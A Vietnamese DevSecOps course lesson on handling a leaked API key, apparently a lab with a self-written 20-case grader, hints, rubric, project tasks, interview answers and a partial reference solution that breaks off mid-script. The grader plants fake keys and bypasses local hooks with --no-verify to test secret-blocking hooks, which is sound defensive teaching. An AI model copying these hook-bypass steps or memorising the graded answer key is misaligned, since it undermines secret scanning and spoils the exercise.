<p>Script nói đã xong. Thực tế nó vừa xoá một tệp <em>đang sạch</em> (bản hiện tại đã đọc khoá từ biến môi trường), khoá cũ vẫn gọi API được, vẫn nằm trong lịch sử, và có thêm một commit mang tên <code>remove key</code> chỉ cho người ngoài biết nên tìm ở đâu.</p>
<p><strong>Vòng làm bài của bạn:</strong> sửa tệp trong <code>cua-toi/</code>, chạy <code>node 03-cham.mjs cua-toi</code>, đọc các dòng <code>FAIL</code>, rồi sửa và chạy lại tới khi 20/20. Lúc mới chép từ <code>khoi-dau/</code> sang, kết quả là 2/20.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Sửa</span><span class="lz-t"><code>cua-toi/</code></span><span class="lz-d">Một biện pháp mỗi lần.</span></div><div class="lz-step"><span class="lz-k">Chấm</span><span class="lz-t"><code>node 03-cham.mjs cua-toi</code></span><span class="lz-d">Đọc ca nào còn đỏ.</span></div><div class="lz-step"><span class="lz-k">Lặp</span><span class="lz-t">Tới 20/20</span><span class="lz-d">Rồi mới mở lời giải.</span></div></div>
<h3>Máy chấm: hai mươi tình huống</h3>
<p>Mỗi tình huống dựng lại hiện trường từ đầu, nên ca này không làm bẩn ca kia. Phần A (K01–K11) chấm script ứng cứu. Phần B (K12–K20) cài ba tệp còn lại vào hook rồi thật sự commit và push. Đây là máy chấm tự viết cho bài này, không phải một công cụ có sẵn.</p>
<table><thead><tr><th>Ca</th><th>Câu hỏi nó đặt ra</th></tr></thead><tbody>
<tr><td>K01, K02, K05</td><td>Khoá cũ chết chưa, khoá mới sống chưa, có thu hồi trước không?</td></tr>
<tr><td>K03, K04</td><td>Bạn có làm lộ thêm lúc xử lý không?</td></tr>
<tr><td>K06, K07</td><td>Còn bản sao ở đâu, ai lạ đã dùng?</td></tr>
<tr><td>K08–K11</td><td>Chạy lại, nhà cấp hỏng, lịch sử có bị viết lại không?</td></tr>
<tr><td>K12–K15, K19</td><td>Khoá mới cùng dạng có lọt qua cửa nào không?</td></tr>
<tr><td>K16–K18, K20</td><td>Có chặn nhầm, mất quy tắc mặc định, hay mở toang khi máy quét hỏng không?</td></tr>
</tbody></table>
<pre><code class="language-javascript">// Máy chấm TỰ VIẾT: mỗi tình huống dựng lại hiện trường rồi chạy bài của bạn.
// Cách dùng: node 03-cham.mjs &lt;thư-mục có ung-cuu.mjs, gitleaks.toml, pre-commit, pre-receive&gt;
import fs from 'node:fs';
import path from 'node:path';
import { buildLab, sh, git, write } from './01-dung-lab.mjs';
import { provider, fingerprint, newKey } from './nha-cung-cap.mjs';

const sol = path.resolve(process.argv[2] ?? 'khoi-dau');
const root = path.resolve('tmp', &#96;dso26-cham-&#36;{path.basename(sol)}&#96;);
const KEY = /lfd_[0-9a-f]{32}/g;
const read = (f) =&gt; (fs.existsSync(f) ? fs.readFileSync(f, 'utf8') : '');
const envKey = (lab) =&gt; read(path.join(lab, 'labflow', '.env')).match(/^DEVICE_INGEST_KEY=(.*)$/m)?.[1] ?? '';
const respond = (lab, extra) =&gt; sh(path.dirname(sol), 'node', [path.join(sol, 'ung-cuu.mjs'), lab], { ...extra });
const report = (lab) =&gt; { try { return JSON.parse(read(path.join(lab, 'evidence', 'su-co.json'))); } catch { return {}; } };
const sameSet = (a, b) =&gt; Array.isArray(a) &amp;&amp; JSON.stringify([...a].sort()) === JSON.stringify([...b].sort());
const refs = (repo) =&gt; git(repo, 'for-each-ref', '--format=%(objectname)').split('&#92;n');
const filesIn = (d) =&gt; (fs.existsSync(d) ? fs.readdirSync(d, { recursive: true }).map((f) =&gt; path.join(d, f)).filter((f) =&gt; fs.statSync(f).isFile()) : []);

let passed = 0; let total = 0;
function check(id, name, fn) {
  total++;
  let ok = false;
  try { ok = fn(buildLab(path.join(root, id))) === true; } catch { ok = false; }
  if (ok) passed++;
  console.log(&#96;&#36;{ok ? 'PASS' : 'FAIL'} &#36;{id} &#36;{name}&#96;);
}

// ---- Phần A: ứng cứu ----
check('K01', 'khoá đã lộ bị từ chối', (s) =&gt; { respond(s.lab); return provider(s.lab).call(s.key, '192.0.2.1') === 401; });
check('K02', 'khoá mới chạy được, .env giữ dòng khác, quyền 600', (s) =&gt; {
  respond(s.lab);
  const text = read(path.join(s.repo, '.env'));
  return envKey(s.lab) !== s.key &amp;&amp; provider(s.lab).call(envKey(s.lab), '192.0.2.1') === 200 &amp;&amp;
    text.includes('PORT=4000&#92;n') &amp;&amp; text.includes('LOG_LEVEL=info&#92;n') &amp;&amp;
    (fs.statSync(path.join(s.repo, '.env')).mode &amp; 0o777) === 0o600;
});
check('K03', 'màn hình không in khoá nào', (s) =&gt; {
  const r = respond(s.lab);
  return r.status === 0 &amp;&amp; envKey(s.lab) !== s.key &amp;&amp; !(r.stdout + r.stderr).match(KEY);
});
check('K04', 'bằng chứng không chứa khoá nào', (s) =&gt; {
  respond(s.lab);
  const files = filesIn(path.join(s.lab, 'evidence'));
  return files.length &gt; 0 &amp;&amp; files.every((f) =&gt; !read(f).match(KEY));
});
check('K05', 'thu hồi là thao tác đầu tiên', (s) =&gt; {
  respond(s.lab);
  const first = provider(s.lab).events()[0];
  return first?.type === 'revoke' &amp;&amp; first.fp === s.fp;
});
check('K06', 'kiểm kê đúng bốn chỗ còn bản sao', (s) =&gt; {
  const msg = git(s.repo, 'log', '--all', '--format=%h', '--abbrev=7', '--grep=thu bang');
  respond(s.lab);
  return sameSet(report(s.lab).places, ['history:scripts/ping.sh', 'history:docs/note.md', &#96;message:&#36;{msg}&#96;,
    'disk:ci-logs/run-42.txt']);
});
check('K07', 'chỉ ra đúng nguồn lạ trong nhật ký', (s) =&gt; { respond(s.lab); return sameSet(report(s.lab).unknownSources, ['198.51.100.77']); });
check('K08', 'chạy lại không cấp thêm khoá', (s) =&gt; {
  respond(s.lab);
  const before = provider(s.lab).events().length;
  const r = respond(s.lab);
  return before === 2 &amp;&amp; r.status === 0 &amp;&amp; provider(s.lab).events().length === 2;
});
check('K09', 'thu hồi hỏng: thoát khác 0, chưa đụng gì', (s) =&gt; {
  const text = read(path.join(s.repo, '.env'));
  const r = respond(s.lab, { LAB_FAIL: 'revoke' });
  return r.status !== 0 &amp;&amp; provider(s.lab).events().length === 0 &amp;&amp; read(path.join(s.repo, '.env')) === text;
});
check('K10', 'cấp khoá hỏng giữa chừng: chạy lại thì xong', (s) =&gt; {
  const r1 = respond(s.lab, { LAB_FAIL: 'issue' });
  const r2 = respond(s.lab);
  return r1.status !== 0 &amp;&amp; r2.status === 0 &amp;&amp; provider(s.lab).status(fingerprint(envKey(s.lab))) === 'active';
});
check('K11', 'script ứng cứu không viết lại lịch sử', (s) =&gt; {
  const before = refs(s.repo);
  respond(s.lab);
  return before.every((sha) =&gt; refs(s.repo).some((now) =&gt; sh(s.repo, 'git', ['merge-base', '--is-ancestor', sha, now]).status === 0));
});

// ---- Phần B: chặn lần sau ----
const install = (s) =&gt; {
  for (const [name, dir] of [['pre-commit', path.join(s.repo, '.git', 'hooks')], ['pre-receive', path.join(s.server, 'hooks')]]) {
    fs.copyFileSync(path.join(sol, name), path.join(dir, name));
    fs.chmodSync(path.join(dir, name), 0o755);
    fs.copyFileSync(path.join(sol, 'gitleaks.toml'), path.join(dir, 'gitleaks.toml'));
  }
};
const commit = (s, file, text, msg, flags = [], extra) =&gt; {
  write(path.join(s.repo, file), text);
  git(s.repo, 'add', '-A');
  return sh(s.repo, 'git', ['commit', '-qm', msg, ...flags], extra).status === 0;
};
const push = (s, ref = 'main', extra) =&gt; sh(s.repo, 'git', ['push', '-q', 'origin', ref], extra).status === 0;
const code = (key) =&gt; &#96;export const fallback = '&#36;{key}';&#92;n&#96;;
// Lách hook ở máy bằng --no-verify, rồi xem máy chủ có chặn không
const rejected = (s, text, msg = 'them tinh nang') =&gt; commit(s, 'src/new.js', text, msg, ['--no-verify']) &amp;&amp; !push(s);

check('K12', 'pre-commit chặn khoá thiết bị mới', (s) =&gt; { install(s); return !commit(s, 'src/new.js', code(newKey()), 'them'); });
check('K13', 'máy chủ chặn dù đã --no-verify', (s) =&gt; { install(s); return rejected(s, code(newKey())); });
check('K14', 'máy chủ chặn khoá nằm trong lời nhắn commit', (s) =&gt; { install(s); return rejected(s, 'ok&#92;n', &#96;thu &#36;{newKey()}&#96;); });
check('K15', 'chú thích gitleaks:allow không mở được cửa máy chủ', (s) =&gt; {
  install(s);
  return rejected(s, &#96;export const fallback = '&#36;{newKey()}'; // gitleaks:allow&#92;n&#96;);
});
check('K16', 'thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua', (s) =&gt; {
  install(s);
  return commit(s, 'test/fixtures/device.json', &#96;{"id":"lfd_&#36;{'0'.repeat(32)}"}&#92;n&#96;, 'du lieu mau') &amp;&amp; push(s);
});
check('K17', 'quy tắc mặc định vẫn còn', (s) =&gt; {
  install(s);
  const fake = 'gh' + 'p_' + newKey().slice(4) + 'Ab9Z';   // token GIẢ ghép lúc chạy
  return rejected(s, &#96;export const token = '&#36;{fake}';&#92;n&#96;);
});
check('K18', 'gitleaks hỏng thì commit và push đều bị chặn', (s) =&gt; {
  install(s);
  const bin = path.join(s.lab, 'bin');
  write(path.join(bin, 'gitleaks'), '#!/bin/sh&#92;nexit 1&#92;n');   // gitleaks GIẢ luôn lỗi
  fs.chmodSync(path.join(bin, 'gitleaks'), 0o755);
  const broken = { PATH: &#96;&#36;{bin}:&#36;{process.env.PATH}&#96; };
  const blocked = !commit(s, 'src/a.js', 'export const a = 1;&#92;n', 'sach', [], broken);
  git(s.repo, 'commit', '-qm', 'sach', '--no-verify', '--allow-empty');
  return blocked &amp;&amp; !push(s, 'main', broken);
});
check('K19', 'máy chủ chặn cả khi đẩy nhánh mới', (s) =&gt; {
  install(s);
  git(s.repo, 'switch', '-q', '-c', 'feat/x');
  return commit(s, 'src/new.js', code(newKey()), 'them', ['--no-verify']) &amp;&amp; !push(s, 'feat/x');
});

check('K20', 'git bên trong gitleaks lỗi thì commit và push đều bị chặn', (s) =&gt; {
  install(s);
  // Làm cho "git diff" và "git log -p" lỗi THẬT trên tệp .js, ở cả hai kho
  for (const [repo, info] of [[s.repo, path.join(s.repo, '.git', 'info')], [s.server, path.join(s.server, 'info')]]) {
    git(repo, 'config', 'diff.broken.textconv', 'false');
    write(path.join(info, 'attributes'), '*.js diff=broken&#92;n');
  }
  const blocked = !commit(s, 'src/a.js', code(newKey()), 'them');
  git(s.repo, 'commit', '-qm', 'them', '--no-verify', '--allow-empty');
  return blocked &amp;&amp; !push(s);
});

console.log(&#96;KẾT QUẢ: &#36;{passed}/&#36;{total}&#96;);
process.exitCode = passed === total ? 0 : 1;</code></pre>
<pre><code class="language-bash">node 03-cham.mjs khoi-dau</code></pre>
<div class="out">FAIL K01 khoá đã lộ bị từ chối
FAIL K02 khoá mới chạy được, .env giữ dòng khác, quyền 600
FAIL K03 màn hình không in khoá nào
FAIL K04 bằng chứng không chứa khoá nào
FAIL K05 thu hồi là thao tác đầu tiên
FAIL K06 kiểm kê đúng bốn chỗ còn bản sao
FAIL K07 chỉ ra đúng nguồn lạ trong nhật ký
FAIL K08 chạy lại không cấp thêm khoá
FAIL K09 thu hồi hỏng: thoát khác 0, chưa đụng gì
FAIL K10 cấp khoá hỏng giữa chừng: chạy lại thì xong
PASS K11 script ứng cứu không viết lại lịch sử
FAIL K12 pre-commit chặn khoá thiết bị mới
FAIL K13 máy chủ chặn dù đã --no-verify
FAIL K14 máy chủ chặn khoá nằm trong lời nhắn commit
FAIL K15 chú thích gitleaks:allow không mở được cửa máy chủ
PASS K16 thay đổi sạch (kể cả khoá mẫu toàn số 0) đi qua
FAIL K17 quy tắc mặc định vẫn còn
FAIL K18 gitleaks hỏng thì commit và push đều bị chặn
FAIL K19 máy chủ chặn cả khi đẩy nhánh mới
FAIL K20 git bên trong gitleaks lỗi thì commit và push đều bị chặn
KẾT QUẢ: 2/20</div>
<p>Hai ca xanh đáng để ý. K11 xanh vì script khởi đầu chỉ thêm commit chứ không viết lại. K16 xanh vì cửa này chẳng chặn gì nên thay đổi sạch đi qua. Một ca “không chặn nhầm” chỉ có nghĩa khi đọc cùng các ca “có chặn”.</p>
<div class="callout danger"><p>Nếu đây là khoá thật: <strong>thu hồi hoặc xoay trước</strong>, rồi mới dọn lịch sử. Commit xoá, hay cả force push (đẩy đè lịch sử), không thu lại được những bản sao người khác đã có. Kịch bản đầy đủ ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</p></div>
<h3>Gợi ý ba bậc</h3>
<p>Dừng ở bậc đầu tiên giúp được bạn. Làm phần A trước, phần B sau. Sau mỗi lần sửa, chạy <code>node 03-cham.mjs cua-toi</code>.</p>
<h4>Bậc 1 — hướng nghĩ</h4>
<ul>
<li>Nếu mất điện ngay sau một dòng bất kỳ của script, lần chạy sau cần hỏi nhà cấp và <code>.env</code> những gì để biết mình đang ở đâu?</li>
<li>Khoá cần dùng để tìm bản sao. Lấy nó từ đâu mà không phải gõ tay hay dán vào lệnh?</li>
<li>Với mỗi hook, hỏi: nó đang quét <em>cái đã có</em> hay <em>cái đang tới</em>?</li>
</ul>
<h4>Bậc 2 — đồ nghề</h4>
<ul>
<li><code>git show &lt;commit&gt;:&lt;đường-dẫn&gt;</code> đọc tệp ở đúng commit mà cảnh báo chỉ. <code>git rev-list --all</code> liệt kê commit của mọi ref. <code>git diff-tree</code> cho biết commit đó đổi tệp nào.</li>
<li>Ghi <code>.env</code> ra tệp tạm rồi <code>fs.renameSync</code> đè lên, để không bao giờ có tệp viết dở.</li>
<li><code>git help hooks</code>, mục <code>pre-receive</code>: mỗi dòng nhận qua stdin (đầu vào chuẩn) là <code>mã-cũ mã-mới tên-ref</code>; mã toàn số 0 nghĩa là ref mới tạo hoặc đang bị xoá.</li>
<li>Các cờ đáng đọc trong <code>gitleaks git --help</code> và <code>gitleaks stdin --help</code>: <code>--log-opts</code>, <code>--config</code>, <code>--exit-code</code>, <code>--ignore-gitleaks-allow</code>.</li>
<li>Đừng chỉ tin mã thoát: thử cho gitleaks quét một khoảng commit không tồn tại, đọc cả những gì nó in ra lẫn <code>$?</code>.</li>
</ul>
<h4>Bậc 3 — gần như lời giải</h4>
<ul>
<li>K08, K10: hỏi trạng thái trước khi làm. Chỉ <code>revoke</code> khi chưa thu hồi; chỉ <code>issue</code> khi khoá trong <code>.env</code> không ở trạng thái <code>active</code>.</li>
<li>K14: <code>gitleaks git</code> không đọc lời nhắn commit. Đưa <code>git log --format=%B &lt;khoảng&gt;</code> qua <code>gitleaks stdin</code>.</li>
<li>K19: ref mới thì khoảng cần quét là <code>&lt;mã-mới&gt; --not --all</code> (những commit chưa ref nào ở máy chủ có).</li>
<li>K16: khoá mẫu toàn số 0 có <strong>entropy</strong> (độ “lộn xộn” của chuỗi) thấp; đặt ngưỡng <code>entropy</code> cho quy tắc.</li>
<li>K20: gộp stderr (đầu ra lỗi) của gitleaks vào một biến bằng <code>2&gt;&amp;1</code>; chặn khi mã thoát khác 0 <em>hoặc</em> log có dòng <code>ERR</code>. Làm ở cả hai hook.</li>
</ul>
<h3>Rubric chấm (10 điểm)</h3>
<p>Máy chấm cho tám điểm đầu; một nhóm chỉ được điểm khi mọi ca trong nhóm đạt. Hai điểm cuối nhờ bạn cùng lớp chấm.</p>
<table><thead><tr><th>Tiêu chí</th><th>Bằng chứng</th><th>Điểm</th></tr></thead><tbody>
<tr><td>Khoá cũ chết, khoá mới sống, thu hồi trước</td><td>K01 K02 K05</td><td>2</td></tr>
<tr><td>Không làm lộ thêm</td><td>K03 K04</td><td>1</td></tr>
<tr><td>Kiểm kê bản sao và nguồn lạ</td><td>K06 K07</td><td>2</td></tr>
<tr><td>Chạy lại và hỏng giữa chừng đều an toàn</td><td>K08 K09 K10 K11</td><td>1</td></tr>
<tr><td>Chặn khoá mới ở máy và máy chủ</td><td>K12 K13 K14 K15 K19</td><td>1</td></tr>
<tr><td>Không chặn nhầm, không mất quy tắc cũ, hỏng thì đóng</td><td>K16 K17 K18 K20</td><td>1</td></tr>
<tr><td>Báo cáo 10 dòng cho mentor: đã làm gì, chưa biết gì, ai làm tiếp</td><td><code>docs/su-co.md</code></td><td>1</td></tr>
<tr><td>Ít nhất ba giới hạn thật của cửa chặn, mỗi cái có cách tái hiện</td><td><code>docs/gioi-han.md</code></td><td>1</td></tr>
</tbody></table>
<h3>🚀 Thử thách thêm</h3>
<ul>
<li>Thêm một khoá <em>thứ hai</em> đã lộ vào hiện trường. Sửa cảnh báo thành một danh sách và giữ nguyên tính chạy lại được.</li>
<li>Nhét khoá vào một tệp <code>.tar.gz</code> trong kho. Đoán trước máy quét có thấy không, rồi tra <code>--max-archive-depth</code> trong <code>gitleaks git --help</code>.</li>
<li>Bịt giới hạn “lời nhắn của tag”: trong <code>pre-receive</code>, nếu <code>git cat-file -t</code> của mã mới là <code>tag</code> thì quét luôn nội dung đối tượng đó. Viết ca chấm K21.</li>
<li>Thêm đường “bỏ qua có lý do” ở máy chủ như bài 2.4: ghi người, lý do, hạn; không lưu khoá.</li>
<li>Viết ca chấm chứng minh script ứng cứu không đưa khoá vào tham số dòng lệnh của tiến trình con (người khác trên cùng máy có thể xem được tham số).</li>
</ul>
<h3>🛠 Mốc dự án 2: bí mật của chính dự án bạn</h3>
<p>Lấy đề tài bạn đã đăng ký ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">bài 0.8</a> (đề tài mẫu: “Đường ống an toàn cho LabFlow”). Mốc 1 đã ghi trạm <code>pre-commit</code> và <code>pr</code> trong bản đồ cổng. Giờ bạn làm cho phần bí mật chạy thật.</p>
<table><thead><tr><th>Đề tài</th><th>Bí mật đáng viết kịch bản đầu tiên</th></tr></thead><tbody>
<tr><td>LabFlow</td><td>Khoá thiết bị IoT và khoá API của trợ lý AI</td></tr>
<tr><td>API bán hàng Express + Prisma</td><td><code>DATABASE_URL</code> và khoá ký token đăng nhập</td></tr>
<tr><td>Đồ án nhóm SWP391</td><td>Tệp <code>.env</code> chuyền tay trong nhóm</td></tr>
<tr><td>Dịch vụ thư viện / đặt lịch khám Spring Boot</td><td>Mật khẩu CSDL trong <code>application.properties</code></td></tr>
<tr><td>Backend app di động MMA301</td><td>Khoá ký app và khoá gửi thông báo đẩy</td></tr>
<tr><td>Blog trên VPS</td><td>Khoá SSH deploy</td></tr>
<tr><td>Tự chọn</td><td>Bí mật mà nếu lộ thì thiệt hại lớn nhất</td></tr>
</tbody></table>
<p>Nộp, ngay trong kho của bạn:</p>
<ol>
<li><code>security/so-bi-mat.yml</code>: ít nhất ba bí mật, mỗi cái có chủ, thiệt hại có thể, nơi thu hồi, ai đang dùng, nhật ký xem ở đâu. Mẫu ở bài 2.5. <strong>Không ghi giá trị.</strong></li>
<li><code>.gitleaks.toml</code> có <code>useDefault = true</code> và ít nhất một quy tắc cho dạng bí mật của riêng dự án, kèm một ca phải bắt và một ca không được bắt.</li>
<li><code>.githooks/pre-commit</code> và job quét trong CI theo <a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">bài 2.2</a> (<code>ci-scan.sh</code> và <code>secret-scan.yml</code>). Nếu kho trên GitHub, kiểm tình trạng push protection theo bài 2.4.<br>Git <em>không</em> tự chạy hook trong <code>.githooks/</code>. Cấp quyền chạy, rồi trỏ Git tới đó; lệnh <code>git config</code> phải chạy <strong>một lần trên mỗi bản clone</strong>, nên ghi vào README cho người mới:<br><code>chmod +x .githooks/pre-commit</code><br><code>git config core.hooksPath .githooks</code><br>Hook mẫu ở bài 2.2 xét mã thoát; thêm cả phép kiểm dòng <code>ERR</code> như lời giải dưới đây. Và bảo đảm <code>.gitignore</code> che cả tệp tạm của <code>.env</code> (ví dụ <code>.env*</code> kèm <code>!.env.example</code>).</li>
<li><code>evidence/quet-lich-su.txt</code>: một lượt quét mọi ref <em>và</em> lời nhắn commit trên kho thật (lệnh dưới đây).</li>
<li><code>docs/su-co-bi-mat.md</code>: kịch bản giờ đầu cho bí mật đáng lo nhất, và một lần <strong>tập dượt</strong> trên môi trường thử, ghi giờ bắt đầu và giờ khoá cũ bị từ chối.</li>
</ol>
<pre><code class="language-bash">mkdir -p evidence
git fetch --all --tags
{
  gitleaks git . --redact --verbose --no-banner --no-color 2&gt;&amp;1
  git log --all --format=%B | gitleaks stdin --redact --verbose --no-banner --no-color 2&gt;&amp;1
} &gt; evidence/quet-lich-su.txt
grep -E ' (ERR|FTL) ' evidence/quet-lich-su.txt</code></pre>
<p>“Mọi ref” ở đây chỉ gồm những ref mà <em>bản clone của bạn đang có</em>, vì vậy phải <code>git fetch --all --tags</code> trước. Ref chỉ nằm trên máy chủ mà fetch thường không kéo về (ví dụ ref của pull request trên GitHub) <strong>không được quét</strong>; ghi điều đó vào tệp bằng chứng. Lệnh <code>grep</code> cuối không được in dòng nào: nếu có, lượt quét đã gặp lỗi và dòng “no leaks found” không đáng tin.</p>
<div class="callout warn"><p>Output chi tiết của gitleaks có tên tác giả và email. Xoá chúng trước khi commit tệp bằng chứng. Tìm thấy bí mật thật thì dừng mốc dự án lại và thu hồi nó trước.</p></div>
<p><strong>Đạt khi:</strong> trên một bản clone đã chạy <code>git config core.hooksPath .githooks</code>, commit một mồi thử đúng dạng khoá của bạn trên nhánh bỏ đi bị hook chặn; cùng mồi đó commit bằng <code>--no-verify</code> thì CI đỏ; sổ không có ô trống ở cột nơi thu hồi; và bạn kể được trong một phút: lộ khoá này thì ai làm gì theo thứ tự nào.</p>
<h3>Ở công ty làm thế nào</h3>
<p>Tuần đầu làm intern DevOps, bạn khó được giao xoay khoá production (môi trường người dùng thật). Chuyện dễ gặp hơn: bạn <em>là người lỡ làm lộ</em>, hoặc người nhìn thấy đầu tiên. Việc đúng là báo ngay cho người phụ trách theo kênh đội quy định, nói khoá nào và ở đâu, không dán giá trị, không tự ý force push.</p>
<table><thead><tr><th>Thói quen có thể gặp (mỗi đội một khác)</th><th>Intern làm được gì</th></tr></thead><tbody>
<tr><td>Security champion (người đầu mối bảo mật trong đội) nhận cảnh báo đầu tiên</td><td>Hỏi tên người đó ngay tuần đầu</td></tr>
<tr><td>Kịch bản (runbook: tờ hướng dẫn làm từng bước) theo từng loại bí mật</td><td>Đọc, và hỏi chỗ nào chưa ai tập thử</td></tr>
<tr><td>Push protection hoặc hook máy chủ do đội nền tảng quản</td><td>Bị chặn thì sửa commit, không tìm cách lách</td></tr>
<tr><td>Ngoại lệ có lý do, người duyệt và hạn</td><td>Không tự thêm <code>gitleaks:allow</code></td></tr>
<tr><td>Bí mật ngắn hạn qua OIDC (CI xin thẻ tạm bằng danh tính của nó, không lưu khoá dài hạn)</td><td>Đọc <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3</a></td></tr>
<tr><td>Khách hàng đòi bằng chứng tuân thủ</td><td>Giữ hồ sơ sự cố và kết quả quét, đã che giá trị</td></tr>
</tbody></table>
<p>Dự án outsourcing thường có thêm danh sách yêu cầu của khách, ví dụ hạn báo sự cố. Hạn đó do hợp đồng quy định: hãy hỏi, đừng đoán.</p>
<p>Trên github.com bạn không cài được hook <code>pre-receive</code> tự viết; ở đó cửa phía máy chủ là push protection của GitHub. Hook <code>pre-receive</code> dùng được khi đội tự quản máy chủ Git (ví dụ GitHub Enterprise Server hay GitLab tự cài, theo cách mỗi sản phẩm cho phép). Ý tưởng thì giống nhau: cửa nằm ở phía người đẩy không sửa được.</p>
<h3>cuongthai.com: cần tới đâu là đủ</h3>
<p>cuongthai.com giữ bí mật trong tệp <code>.env</code> trên VPS, deploy bằng <code>deploy-nha.sh</code>, và GitHub Actions hiện chỉ chạy lint/typecheck (kiểm lỗi kiểu viết và kiểu dữ liệu). Có một chuyện thật đáng nhớ: ngày 10/10/2026, chạy test ở máy cá nhân với khoá R2 thật đã để rác test trên bucket production, phải dọn tay 98 tệp. Đó không phải vụ lộ khoá, nhưng cùng một bài học: khoá thật nằm ở chỗ không cần nó thì sớm muộn bị dùng nhầm. Cách sửa là “hộp cát” lưu trữ và email khi không phải production.</p>
<p>Với một người và một VPS, phần đáng làm thường là: một tờ sổ bí mật, một hook <code>pre-commit</code>, push protection nếu gói và kho cho phép, và tập xoay một khoá một lần. Chưa cần kho bí mật tập trung hay script tự động xoay. Khi nhiều người cùng có quyền, nhiều máy cùng dùng một khoá, hoặc khách hàng đòi nhật ký, lúc đó tự động hoá mới đáng công.</p>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/fresher) “Lỡ commit khoá API và đã push. Em làm gì, theo thứ tự?”</strong><br>Mẫu: Báo người phụ trách; thu hồi khoá ở nơi cấp; cấp khoá mới và nạp lại ứng dụng; đọc nhật ký sử dụng; sau đó mới dọn lịch sử và thêm quy tắc chặn. <em>Đào sâu: vì sao không dọn lịch sử trước?</em> Vì bản sao đã có ở clone, fork, log; dọn không làm khoá mất hiệu lực mà còn tốn thời gian. <em>Lỗi hay gặp:</em> “em xoá tệp rồi commit lại”.</p>
<p><strong>2. (Intern/fresher) “Có hook pre-commit rồi, sao còn quét ở máy chủ hay CI?”</strong><br>Mẫu: Hook ở máy bỏ qua được bằng <code>--no-verify</code>, clone mới chưa chắc đã cài, sửa trên web không đi qua nó. <em>Đào sâu: CI và pre-receive khác gì?</em> Với <code>pre-receive</code>, khoá <em>đã được truyền tới máy chủ</em> nhưng không được nhận vào kho (không ai fetch được qua ref); commit ở máy mình vẫn phải sửa, và có xoay khoá hay không tuỳ ai đọc được dữ liệu hoặc log phía máy chủ. CI chạy sau khi commit đã nằm trong kho, ai có quyền đọc đều lấy được, nên khoá thật phải thu hồi. <em>Lỗi hay gặp:</em> coi CI đỏ là đã “chặn được lộ”.</p>
<p><strong>3. (1–2 năm) “Em viết script tự xoay khoá. Làm sao để nó an toàn khi chết giữa chừng?”</strong><br>Mẫu: Mỗi bước hỏi trạng thái rồi mới làm; ghi cấu hình bằng cách đổi tên nguyên tử; lỗi thì thoát khác 0 và nói rõ đã tới đâu; không in giá trị. <em>Đào sâu: cấp khoá thành công nhưng ghi tệp hỏng thì sao?</em> Có một khoá sống không ai dùng: lần chạy sau cấp khoá nữa, nên cần liệt kê và thu hồi khoá mồ côi. <em>Lỗi hay gặp:</em> “bọc try/catch rồi bỏ qua lỗi”.</p>
<p><strong>4. (3+ năm) “Làm sao biết khoá đã lộ có bị dùng không?”</strong><br>Mẫu: Lọc nhật ký của nhà cấp theo mã khoá từ lúc lộ, đối chiếu nguồn, giờ và thao tác với những gì mình biết. <em>Đào sâu: không thấy gì lạ thì kết luận gì?</em> Chỉ kết luận “không thấy trong phần nhật ký còn giữ”; kẻ xấu có thể gọi từ đúng máy của mình hoặc ngoài thời gian lưu. <em>Lỗi hay gặp:</em> “không thấy gì nên không bị”.</p>
<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Đây là một cách qua hai mươi ca, không phải cách duy nhất. <code>loi-giai/ung-cuu.mjs</code>:</p>
<pre><code class="language-javascript">// Ứng cứu THAM KHẢO: thu hồi → cấp mới → đọc nhật ký → thử → kiểm kê → ghi hồ sơ.
// Cách dùng: node ung-cuu.mjs &lt;thư-mục-lab&gt;   (chạy lại bao nhiêu lần cũng được)
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { provider, fingerprint } from '../nha-cung-cap.mjs';

const lab = path.resolve(process.argv[2]);
const repo = path.join(lab, 'labflow');
const envFile = path.join(repo, '.env');
const git = (...a) =&gt; execFileSync('git', ['-C', repo, ...a], { encoding: 'utf8' });
const alert = JSON.parse(fs.readFileSync(path.join(lab, 'canh-bao.json'), 'utf8'));
const api = provider(lab);
const step = (text) =&gt; console.log(&#96;&#36;{new Date().toISOString().slice(11, 19)}  &#36;{text}&#96;);

// 0. Lấy khoá đã lộ từ đúng chỗ cảnh báo chỉ. Chỉ giữ trong bộ nhớ, ra ngoài chỉ là vân tay
const leaked = git('show', &#96;&#36;{alert.commit}:&#36;{alert.path}&#96;).match(/lfd_[0-9a-f]{32}/)?.[0];
if (!leaked) throw new Error('không thấy khoá ở chỗ cảnh báo chỉ');
const fp = fingerprint(leaked);

// 1. THU HỒI trước. Hỏng thì ném lỗi, script dừng ngay tại đây
const already = api.status(fp) === 'revoked';
if (!already) api.revoke(fp);
step(&#96;khoá &#36;{fp}: &#36;{already ? 'đã thu hồi từ trước' : 'vừa thu hồi'}&#96;);

// 2. Cấp mới, chỉ khi .env chưa cầm một khoá đang sống
const text = fs.readFileSync(envFile, 'utf8');
const current = text.match(/^DEVICE_INGEST_KEY=(.*)$/m)[1];
if (api.status(fingerprint(current)) !== 'active') {
  const fresh = api.issue();
  const tmp = &#96;&#36;{envFile}.tmp&#96;;
  try {
    fs.writeFileSync(tmp, text.replace(/^DEVICE_INGEST_KEY=.*$/m, () =&gt; &#96;DEVICE_INGEST_KEY=&#36;{fresh}&#96;), { mode: 0o600 });
    fs.renameSync(tmp, envFile);          // đổi tên: .env không bao giờ ở trạng thái viết dở
  } finally {
    fs.rmSync(tmp, { force: true });      // lỗi thì không bỏ lại tệp tạm chứa khoá mới
  }
  step(&#96;đã cấp khoá mới &#36;{fingerprint(fresh)}, ghi vào .env&#96;);
}

// 3. Đọc nhật ký TRƯỚC khi tự gọi thử, để lượt thử của mình không lẫn vào
const unknownSources = [...new Set(api.log()
  .filter((e) =&gt; e.fp === fp &amp;&amp; e.code === 200 &amp;&amp; !alert.knownSources.includes(e.ip))
  .map((e) =&gt; e.ip))];

// 4. Thử: cũ phải 401, mới phải 200
const mine = alert.knownSources[0];
const now = fs.readFileSync(envFile, 'utf8').match(/^DEVICE_INGEST_KEY=(.*)$/m)[1];
const [oldCode, newCode] = [api.call(leaked, mine), api.call(now, mine)];
